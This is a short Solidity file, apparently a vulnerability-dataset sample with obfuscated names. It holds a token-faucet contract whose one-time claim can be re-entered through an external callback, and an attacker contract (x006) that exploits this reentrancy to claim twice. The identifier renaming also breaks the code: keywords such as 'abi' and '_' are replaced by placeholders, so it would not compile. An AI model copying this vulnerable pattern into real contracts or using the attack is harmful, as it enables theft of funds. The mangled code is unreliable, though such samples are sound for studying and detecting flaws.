





pragma solidity ^0.4.24;

contract x002 {
  mapping (address => uint) public x012;
  string constant x009 = "Nu Token";

  
  
  function x005() x008 x010  public{
    x012[msg.sender] += 20;
  }

  
  modifier x010() {
    require(keccak256(x004.encodePacked("Nu Token")) == x001(msg.sender).x010());
    x003;
  }
  
  modifier x008 {
      require(x012[msg.sender] == 0);
      x003;
  }
}

contract x001{
    function x010() external pure returns(bytes32){
        return(keccak256(x004.encodePacked("Nu Token")));
    }
}

contract x006{ 
    bool x007;
    function x010() external returns(bytes32){
        if(!x007){
            x007 = true;
            x002(msg.sender).x005();
        }
        return(keccak256(x004.encodePacked("Nu Token")));
    }
    function call(address x011) public{
        x002(x011).x005();
    }
}
